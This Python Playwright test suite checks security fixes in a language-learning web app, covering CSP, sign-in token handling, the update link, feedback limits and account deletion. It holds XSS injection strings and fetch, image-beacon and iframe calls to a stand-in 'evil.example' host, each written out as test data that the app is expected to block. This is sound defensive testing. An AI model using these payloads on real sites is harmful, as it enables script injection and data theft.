#!/usr/bin/env python3
"""Security fixes from the audit (content v47): safe quoting in onclick, Google sign-in link only after tapping Google,
fixed APK download link, leaderboard retry after a refused save."""
import asyncio
import base64
import json
import pathlib
import time

from playwright.async_api import async_playwright

URL = (pathlib.Path(__file__).resolve().parent.parent / "build" / "index.html").as_uri()
APK = """window.__open=[];window.__g=0;window.AndroidApp={setDark(){},appInfo(){return JSON.stringify({versionName:'1.3.0',versionCode:6})},
  checkUpdates(){},reloadApp(){},openUrl(u){__open.push(u)},googleSignIn(){__g++},shareData(t,x){window.__shared=[t,x];return true}};window.__noWelcome=1;window.__noFun=1;
  window.__csp=[];document.addEventListener('securitypolicyviolation',e=>__csp.push(e.violatedDirective+' '+e.blockedURI));"""
CALLS = {"idp": 0, "commit": 0, "commitStatus": 200, "deleted": [], "accDelete": 0, "patch": 0}
def jwt(auth_time):
    b = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip("=")
    return b({"alg": "RS256"}) + "." + b({"user_id": "g1", "auth_time": int(auth_time)}) + ".sig"
async def handle(route):
    url = route.request.url
    if "accounts:createAuthUri" in url:
        CALLS["authUri"] = json.loads(route.request.post_data or "{}")
        return await route.fulfill(status=200, content_type="application/json", body=json.dumps({"authUri": "https://accounts.google.com/o/oauth2/auth?response_type=code&state=s1", "sessionId": "sess-1"}))
    if "accounts:signInWithIdp" in url:
        CALLS["idp"] += 1; CALLS["idpBody"] = json.loads(route.request.post_data or "{}")
        if CALLS.get("idpFail"): return await route.fulfill(status=400, content_type="application/json", body='{"error": {"message": "INVALID_IDP_RESPONSE"}}')
        return await route.fulfill(status=200, content_type="application/json", body=json.dumps({"idToken": jwt(time.time()), "refreshToken": "rf-g1", "expiresIn": "3600", "localId": "g1", "email": "x@y.de", "displayName": "X"}))
    if "accounts:signUp" in url:   # the hidden anonymous account used to send feedback without an account
        CALLS["anon"] = CALLS.get("anon", 0) + 1
        if CALLS.get("anonOff"): return await route.fulfill(status=400, content_type="application/json", body='{"error": {"message": "ADMIN_ONLY_OPERATION"}}')
        return await route.fulfill(status=200, content_type="application/json", body=json.dumps({"idToken": "anon-token", "refreshToken": "rf-anon", "expiresIn": "3600", "localId": "anon1"}))
    if "/documents/fbmeta/" in url and CALLS.get("fbmeta"): return await route.fulfill(status=200, content_type="application/json", body=json.dumps({"fields": CALLS["fbmeta"]}))
    if ":commit" in url:
        CALLS["commit"] += 1; CALLS["commitBody"] = json.loads(route.request.post_data or "{}")
        return await route.fulfill(status=CALLS["commitStatus"], content_type="application/json", body="{}")
    if "accounts:delete" in url: CALLS["accDelete"] += 1; return await route.fulfill(status=200, content_type="application/json", body="{}")
    if "firestore.googleapis.com" in url and route.request.method == "DELETE": CALLS["deleted"].append(url.split("/documents/")[1]); return await route.fulfill(status=200, content_type="application/json", body="{}")
    if "firestore.googleapis.com" in url and route.request.method == "PATCH": CALLS["patch"] += 1
    if "web3forms" in url: CALLS["web3forms"] = 1
    if "googleapis.com" in url: return await route.fulfill(status=404, content_type="application/json", body='{"error":{"code":404}}')
    await route.continue_()
async def main():
    fails = []
    def check(name, cond): print(("✓ " if cond else "✗ ") + name); cond or fails.append(name)
    async with async_playwright() as p:
        b = await p.chromium.launch(channel="chrome", args=["--no-sandbox"])
        ctx = await b.new_context(viewport={"width": 393, "height": 852}); await ctx.add_init_script(APK); await ctx.route("**/*", handle)
        pg = await ctx.new_page(); errs = []; pg.on("pageerror", lambda e: errs.append(str(e)))
        await pg.goto(URL); await pg.evaluate("FIREBASE.apiKey='k'; FIREBASE.projectId='p'; FIREBASE.webClientId='c'; render()"); await pg.wait_for_timeout(300)

        # ---- 1. buttons without inline code (content v49): act() passes any text unchanged, injected code never runs
        nasty = ["geht's", "a\\'b", 'say "hi"', "x\\", "</button><img src=x onerror=window.__pwn=1>", "'); window.__pwn=1; ('"]
        got = await pg.evaluate("""list => list.map(s => { window.__t = v => { window.__got = v; }; const d = document.createElement('div');
            d.innerHTML = '<button ' + act('click', ['__t', s]) + '>x</button>'; document.body.appendChild(d); d.firstChild.click(); d.remove(); return window.__got; })""", nasty)
        check("act(): every nasty text arrives unchanged", got == nasty)
        await pg.evaluate("""(() => { const d = document.createElement('div'); d.id = 'inj';
            d.innerHTML = '<img src=x onerror="window.__pwn=1"><button onclick="window.__pwn=2">a</button><button data-on-click="x_0">b</button>';
            document.body.appendChild(d); d.querySelectorAll('button').forEach(b => b.click()); })()"""); await pg.wait_for_timeout(300)
        check("injected onerror/onclick code does not run (CSP)", not await pg.evaluate("window.__pwn"))
        await pg.evaluate("setTimeout('window.__ev = 1', 0)"); await pg.wait_for_timeout(200)   # runs later as page code (the test's own evaluate is exempt from CSP)
        csp = await pg.evaluate("document.querySelector('meta[http-equiv=Content-Security-Policy]').content")
        check("code built from text is blocked (no eval)", not await pg.evaluate("window.__ev") and "unsafe-eval" not in csp and "unsafe-inline" not in csp.split("script-src")[1].split(";")[0])
        check("the page has no inline handlers left", await pg.evaluate("document.querySelectorAll('#app [onclick], #app [oninput], #app [onchange], #app [onkeydown]').length") == 0)
        blocked = await pg.evaluate("__csp.splice(0)")   # these were on purpose; the check at the end wants none from normal use
        check("the CSP reported the blocked injected code", len(blocked) >= 2 and all(v.startswith("script-src") for v in blocked))
        await pg.evaluate("document.getElementById('inj').remove()")
        check("esc() escapes the single quote too", await pg.evaluate("esc(\"a'b\")") == "a&#39;b")

        # ---- feedback goes to Firebase (content v49+): one message a minute, 5 in 24 hours (checked here and by the database rules)
        ts = lambda ago: {"timestampValue": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - ago))}
        async def send(text):
            await pg.evaluate("feedbackSheet()"); await pg.wait_for_timeout(300)
            await pg.fill("#fbMsg", text); c = CALLS["commit"]; await pg.click("#fbSend"); await pg.wait_for_timeout(700); return CALLS["commit"] - c
        def fbdoc():
            w = [x for x in CALLS.get("commitBody", {}).get("writes", []) if "/feedback/" in x.get("update", {}).get("name", "")]
            return w[0] if w else {}
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); localStorage.removeItem('dd_fb_anon'); window.AndroidApp.seal = t => 'v1:' + btoa(t).split('').reverse().join('')")
        check("feedback: first message is saved", await send("Test message one") == 1 and fbdoc()["update"]["name"].endswith("/feedback/anon1_1_1")
              and fbdoc()["update"]["fields"]["message"] == {"stringValue": "Test message one"} and CALLS.get("anon") == 1)
        kept = await pg.evaluate("localStorage.getItem('dd_fb_anon')")
        check("feedback: the hidden account's sign-in is stored encrypted", "rf-anon" not in kept and '"rtBox":"v1:' in kept)
        await pg.evaluate("delete window.AndroidApp.seal")
        check("feedback: a second message within a minute is held back", await send("Test message two") == 0 and "wait a minute" in await pg.locator("#fbErr").inner_text())
        await pg.evaluate("localStorage.setItem('dd_fb_sent', JSON.stringify([1, 2, 3, 4, 5].map(i => Date.now() - i * 3600e3)))")
        c = CALLS["commit"]; await pg.click("#fbSend"); await pg.wait_for_timeout(400)
        check("feedback: at most 5 a day", CALLS["commit"] == c and "5 messages today" in await pg.locator("#fbErr").inner_text())
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); closeSheet()"); await pg.wait_for_timeout(300)
        CALLS["fbmeta"] = {"n": {"integerValue": "1"}, "w": {"integerValue": "1"}, "start": ts(3600), "last": ts(120)}
        check("feedback: the next message uses the next counter step and the same hidden account",
              await send("Test message three") == 1 and fbdoc()["update"]["name"].endswith("/feedback/anon1_1_2") and CALLS.get("anon") == 1)
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); closeSheet()"); await pg.wait_for_timeout(300)
        CALLS["fbmeta"] = {"n": {"integerValue": "5"}, "w": {"integerValue": "3"}, "start": ts(25 * 3600), "last": ts(3600)}
        check("feedback: after 24 hours a new window starts", await send("Test message four") == 1 and fbdoc()["update"]["name"].endswith("/feedback/anon1_4_1"))
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); closeSheet()"); await pg.wait_for_timeout(300)
        CALLS["fbmeta"] = {"n": {"integerValue": "5"}, "w": {"integerValue": "4"}, "start": ts(3 * 3600), "last": ts(3600)}
        check("feedback: the server's count is respected (6th in 24 hours held back)", await send("Test message five") == 0 and "5 messages in 24 hours" in await pg.locator("#fbErr").inner_text())
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); closeSheet()"); await pg.wait_for_timeout(300)
        CALLS["fbmeta"] = None; CALLS["commitStatus"] = 403
        check("feedback: refused by the database rules → explained, email app offered", await send("Test message six") == 1
              and "at most 5 in 24 hours" in await pg.locator("#fbErr").inner_text() and await pg.locator("#fbErr button").count() == 1)
        CALLS["commitStatus"] = 200
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); localStorage.removeItem('dd_fb_anon'); closeSheet()"); await pg.wait_for_timeout(300)
        CALLS["anonOff"] = True
        check("feedback: if anonymous sign-in is off in Firebase → clear message, nothing sent", await send("Test message seven") == 0
              and "switched on" in await pg.locator("#fbErr").inner_text())
        CALLS["anonOff"] = False
        check("feedback: the old form service is never used", not CALLS.get("web3forms"))
        await pg.evaluate("localStorage.removeItem('dd_fb_sent'); closeSheet()"); await pg.wait_for_timeout(300)

        # ---- 2. Google sign-in link from outside is ignored
        await pg.evaluate("onGoogleToken('attacker-token')"); await pg.wait_for_timeout(400)
        check("token without tapping Google: ignored, no sign-in", CALLS["idp"] == 0 and await pg.evaluate("!SES"))
        check("user sees why", "Sign-in link ignored" in await pg.locator(".toast").inner_text())
        await pg.evaluate("localStorage.setItem('dd_gstart', String(Date.now() - 11 * 60 * 1000)); onGoogleToken('late-token')"); await pg.wait_for_timeout(400)
        check("token more than 10 minutes after tapping Google: ignored", CALLS["idp"] == 0)
        await pg.evaluate("authSheet('in')"); await pg.wait_for_timeout(200)
        await pg.evaluate("googleStart()"); check("tapping Google opens the Google sign-in", await pg.evaluate("__g") == 1)
        await pg.evaluate("onGoogleToken('good-token')"); await pg.wait_for_timeout(800)
        check("token right after tapping Google: signed in", CALLS["idp"] == 1 and await pg.evaluate("!!SES && SES.uid === 'g1'"))
        await pg.evaluate("onGoogleToken('second-token')"); await pg.wait_for_timeout(400)
        check("a second token is not accepted (only once per tap)", CALLS["idp"] == 1)

        # ---- 2b. app 1.4.1+: Google returns a one-time code, which only works with the session this phone kept
        await pg.evaluate("SES = null; sesSave(); window.AndroidApp.googleSignInUrl = u => { window.__gu = u; }; authSheet('in')"); await pg.wait_for_timeout(200)
        await pg.evaluate("googleStart()"); await pg.wait_for_timeout(400)
        check("code flow: Firebase is asked for Google's code page", CALLS.get("authUri", {}).get("authFlowType") == "CODE_FLOW" and await pg.evaluate("window.__gu") == "https://accounts.google.com/o/oauth2/auth?response_type=code&state=s1" and await pg.evaluate("__g") == 1)
        await pg.evaluate("onGoogleCode('code=4%2Fabc&state=s1')"); await pg.wait_for_timeout(800)
        body = CALLS.get("idpBody", {})
        check("code flow: signed in with the code and this phone's session", CALLS["idp"] == 2 and body.get("sessionId") == "sess-1" and body.get("requestUri", "").endswith("/auth/?code=4%2Fabc&state=s1") and "postBody" not in body and await pg.evaluate("!!SES && SES.uid === 'g1'"))
        await pg.evaluate("onGoogleCode('code=4%2Fdef&state=s1')"); await pg.wait_for_timeout(400)
        check("code flow: a second code is not accepted", CALLS["idp"] == 2)
        CALLS["idpFail"] = True
        await pg.evaluate("SES = null; sesSave(); authSheet('in')"); await pg.wait_for_timeout(200)
        await pg.evaluate("googleStart()"); await pg.wait_for_timeout(400); await pg.evaluate("onGoogleCode('code=4%2Fxyz&state=s1')"); await pg.wait_for_timeout(800)
        check("code flow failed: the user is told to try again", CALLS["idp"] == 3 and await pg.evaluate("!SES") and "try again" in (await pg.locator(".toast").inner_text()).lower())
        await pg.evaluate("authSheet('in'); googleStart()"); await pg.wait_for_timeout(400)
        check("after a failed code sign-in the older way is used", await pg.evaluate("__g") == 2)
        CALLS["idpFail"] = False

        # ---- 2c. app 1.4.1+: the refresh token is stored only encrypted by the phone's key store
        await pg.evaluate("SES = {uid: 'g1', email: 'x@y.de', name: 'X', idToken: 'id', refreshToken: 'rf-secret', exp: Date.now() + 3e6}; sesSave()")
        check("old app: token stored as before", "rf-secret" in await pg.evaluate("localStorage.getItem('dd_session_v1')"))
        await pg.evaluate("window.AndroidApp.seal = t => 'v1:' + btoa(t).split('').reverse().join(''); window.AndroidApp.unseal = b => atob(b.slice(3).split('').reverse().join('')); sesSave()")
        raw = await pg.evaluate("localStorage.getItem('dd_session_v1')")
        check("new app: the refresh token is not stored in plain text", "rf-secret" not in raw and '"rtBox":"v1:' in raw)
        await pg.evaluate("SES = null; sesLoad()")
        check("new app: the encrypted token is read back", await pg.evaluate("SES && SES.refreshToken") == "rf-secret")
        await pg.evaluate("window.AndroidApp.unseal = b => null; SES = null; sesLoad()")
        check("key store can't read it: no token (sign in again), no crash", await pg.evaluate("!!SES && !SES.refreshToken"))
        await pg.evaluate("delete window.AndroidApp.seal; delete window.AndroidApp.unseal; delete window.AndroidApp.googleSignInUrl; localStorage.removeItem('dd_gold')")
        await pg.evaluate("SES = null; sesSave(); localStorage.setItem('dd_gstart', String(Date.now())); onGoogleToken('good-token-2')"); await pg.wait_for_timeout(800)   # signed in again for the next checks

        # ---- 3. APK update always opens the official download link
        await pg.evaluate("STACK=[{s:'home',tab:'learn'}]; render(); showUpdateBanner('apk', '1.4.0', 'https://evil.example/fake.apk', 7, true, 'notes')"); await pg.wait_for_timeout(400)
        await pg.click("#uYes"); await pg.wait_for_timeout(200)
        opened = await pg.evaluate("__open")
        check("update button opens the official APK link, not the one from version.json", opened[-1:] == ["https://abrarkhan009.github.io/deutsch-daily/download/DeutschDaily.apk"])

        # ---- 4. refused leaderboard save is tried again later
        CALLS["commitStatus"] = 403
        await pg.evaluate("ST.lbShowAt = Date.now(); S().lbShow = true; CLOUD.pulled = true; LB_RETRY && clearTimeout(LB_RETRY); LB_RETRY = null; lbPush()"); await pg.wait_for_timeout(600)
        check("refused leaderboard save → tried again a minute later", await pg.evaluate("LB_RETRY !== null"))
        CALLS["commitStatus"] = 200

        # ---- 5. username accounts get an address nobody can receive mail at (deutschdaily.app belongs to someone else)
        check("username → address under the app's own Firebase domain", await pg.evaluate("toAuthEmail('Ali_K')") == "ali_k@users.deutsch-daily-525aa.web.app")
        check("old username domain still recognised", await pg.evaluate("isUsernameEmail('x@users.deutschdaily.app') && isUsernameEmail('x@users.deutsch-daily-525aa.web.app') && !isUsernameEmail('x@gmail.com')"))
        check("admin = developer's account IDs, not an email", await pg.evaluate("SES.email = 'engrabrar1990@gmail.com'; SES.verified = true; !isAdminUser()"))

        # ---- 6. download my data
        await pg.evaluate("navTo('settings')"); await pg.wait_for_timeout(300)
        await pg.locator("button", has_text="Download my data").click(); await pg.wait_for_timeout(1000)
        data = json.loads(await pg.evaluate("EXPORT_TEXT"))
        check("data download: this phone's progress, the account and the online data", "onThisPhone" in data and data["account"]["id"] == "g1" and "online" in data and "error" not in data["online"])
        await pg.locator(".sheet button", has_text="Share / save").click(); await pg.wait_for_timeout(200)
        shared = await pg.evaluate("window.__shared")
        check("Share / save hands the JSON to Android's share menu", shared and json.loads(shared[1])["account"]["id"] == "g1")
        await pg.evaluate("closeSheet(true)")

        # ---- 7. delete my account
        await pg.evaluate("SES.idToken = 'x.' + btoa(JSON.stringify({auth_time: Math.floor(Date.now() / 1000) - 3600})) + '.y'; SES.exp = Date.now() + 3e6; render()")
        await pg.locator("button", has_text="Delete account").click(); await pg.wait_for_timeout(300)
        check("delete asks first and says it can't be undone", "can't be undone" in await pg.locator(".sheet").inner_text())
        await pg.click("#delGo"); await pg.wait_for_timeout(500)
        check("signed in long ago: asked to sign in again, nothing deleted", "sign in again" in await pg.locator("#delErr").inner_text() and not CALLS["deleted"] and not CALLS["accDelete"])
        await pg.evaluate(f"SES.idToken = {json.dumps(jwt(time.time()))}"); before = (CALLS["commit"], CALLS["patch"])
        await pg.click("#delGo"); await pg.wait_for_timeout(800)
        check("leaderboard entry and online progress deleted", sorted(CALLS["deleted"]) == ["leaderboard/g1", "users/g1"])
        check("account deleted and signed out", CALLS["accDelete"] == 1 and await pg.evaluate("SES === null"))
        await pg.wait_for_timeout(4500)
        check("nothing saved online again afterwards", (CALLS["commit"], CALLS["patch"]) == before)
        check("progress on this phone stays", await pg.evaluate("Object.keys(ST.learned).length >= 0 && !!localStorage.getItem('dd_state_v1')"))

        # ---- 8. Content-Security-Policy: only the app's own servers, no frames
        check("normal use caused no policy violation", await pg.evaluate("__csp.length") == 0 or print(await pg.evaluate("__csp")))
        blocked = await pg.evaluate("""fetch('https://evil.example/steal?t=1').then(() => 'sent', () => 'blocked')""")
        check("sending data to another server is blocked", blocked == "blocked")
        await pg.evaluate("""new Image().src = 'https://evil.example/p.gif'; const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f)"""); await pg.wait_for_timeout(500)
        v = await pg.evaluate("__csp")
        check("image beacons and frames to other servers are blocked", any(x.startswith("img-src") for x in v) and any(x.startswith("frame-src") for x in v) and any(x.startswith("connect-src") for x in v))
        check("no JS errors", not errs)
        await b.close()
    print("\n" + ("ALL PASSED" if not fails else "FAILED: " + ", ".join(fails))); raise SystemExit(1 if fails else 0)
asyncio.run(main())
